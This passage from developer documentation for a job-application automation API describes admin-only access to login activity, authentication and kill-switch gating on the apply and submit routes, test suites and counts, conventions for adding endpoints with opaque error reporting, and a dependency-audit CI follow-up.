`created_by` records who *added* a row and nothing more.

`GET /api/activity?limit=N` serves the merged, time-ordered feed. Its login
events carry client IPs and are therefore **admin-only**, decided from the
caller's role rather than a query parameter; `includes_login_events` in the
response explains why sign-in history is absent for a non-admin.

### Apply-Gated Routes Auth (unchanged, documented for clarity)

- `POST /api/apply/{fp}/intent` + `/submit` + tracker reconcile: **session OR `APPLY_API_TOKEN` only**
- `/submit` additionally requires, when the caller uses a session, that the
  session's role is `admin` (`require_submit_actor`)
- General `API_TOKEN` **never accepted** on these routes
- `SUBMIT_ENABLED=False` kill-switch still gates `/submit` (403) regardless of
  auth, and is evaluated **before** the actor dependency so the 403 ordering is
  preserved

## 5. Testing

Latest local results (2026-10-16), including tracker/environment regressions, with lock-only
dependencies: **1042 pytest passed, 8 skipped; 68 frontend E2E passed**.
`test_api_tracker_contract.py` adds 22 routing/status/notes/auth/error and runner
contracts; `tracker.test.mjs` adds 22 interaction cases against real services
with fake Sheets only. Six environment checks reproduce missing auth pins
causing late-dotenv 401s and prove the existing harness pins prevent them; no
production auth changes were needed. Earlier counts predate these tests;
see `TESTER.md` for skips and browser/runtime limits. Native Docker checks and
all other GitHub CI jobs passed at `0971322` (run 38743655019); raw logs were not
available in this sandbox. See `deploy/DOCKER_CI_VERIFICATION.md`. The following describes
foundational coverage rather than current per-file test totals:
(`venv\Scripts\python.exe -m pytest tests/ -q`):
`test_api_phase1.py` (18: faked `cache._read_tab_values` +
`_load_enrichment_map` — no credentials, no network; covers list/tab-400,
search+source+limit, enrichment join + `""→null`, get-one/404, stats snapshot,
tracker list/filter/APPLIED-header-fork preservation/create/patch-400/patch-404/patch-ok, refresh + refresh-400, health
secrets + heavy-import guards), `test_api_phase2.py`, `test_api_apply.py`
(fill-only happy path, default-review, 404, non-review → 400, dream → 422,
no heavy imports, kill-switch 403 on intent/submit when disabled,
attachment-gate refusals, field-readback gate (verified/repaired proceed;
mismatch/unavailable/missing_required never click) + minimum-profile gate
(name first_name/full_name + email required), bind-guard refuse/allow), `test_api_cv.py`
(profile GET/PUT + variants), `test_api_materials.py` (resume/cover-letter),
`test_api_freshness.py` (12-row Sheet mirror, refresh drops stale),
`test_api_jobs_contract.py` (ground-truth window + stale-row handling),
`test_auto_applier.py`, `test_country_filter.py`, and
`test_apply_submit_primitives.py` (fill fakes incl. attachment verification,
isolated claim/intent/validation/verification primitives incl. consumed-intent
replacement and failed_refunded-claim retry, score-coercion params; exact Lever
confirmation text is a deliberate skip pending a free live observation).
`test_api_apply.py` stubs the ATS fill
runner; tests do not launch actual ATS pages. Route-level 2b contract suite:
intent/submit routes are mounted and covered (kill-switch 403, auth, triple
gate, claim-first, attachment gate, status matrix). Mirror the Phase 1 fake
pattern for new endpoints (fake `cache.*`, assert
status codes, never hit live Sheets).

## 6. Adding an endpoint (convention)

1. Schema in `schemas.py` (nullable fields, `""→null` validators).
2. Sheet/cache accessor in `cache.py` (lazy imports, never crash → `[]`/`None`).
3. New file in `routers/` (or extend the matching group file) + `include_router`.
4. **Errors**: a broad `except Exception` must `raise failure("<Action>", exc)`
   from `api/errors.py` — never `detail=f"...: {e}"`. The traceback goes to the
   server log under a short incident id and the caller gets the action name plus
   that id, which is greppable in `docker compose logs api`. Messages you wrote
   *for* the caller (`ValueError` from `cache.refresh`, the `DreamTierForbidden`
   family) keep going out verbatim; making those opaque hides nothing and breaks
   the dashboard. `tests/test_error_disclosure.py` walks every router's AST and
   fails the build on a new leak.
5. Tests in `tests/test_api_<group>.py` following the Phase 1 fake pattern.
6. Frontend fn in `js/api.js` + row in README endpoint table.


### 2026-10-16 CI/security follow-up

Host API/dashboard CI now install the same lock as Docker and pip-audit. The
new MCP finding is fixed with MCP 1.30.0, using a deliberate CrewAI rollback
to 1.6.1 whose declared bounds permit it. Real offline SDK factory/kickoff/
provider-construction tests guard the application's APIs, including native-image
jobs. The existing JSON-repair risk remains on required 0.25.2; it is not fixed
or silently represented as a clean dependency tree. Audit: 43 known findings,
none new. Failure annotations preserve command exit status. Full tradeoffs and
limits: `deploy/CI_FAILURE_REMEDIATION.md`; latest hosted status: PR #31.
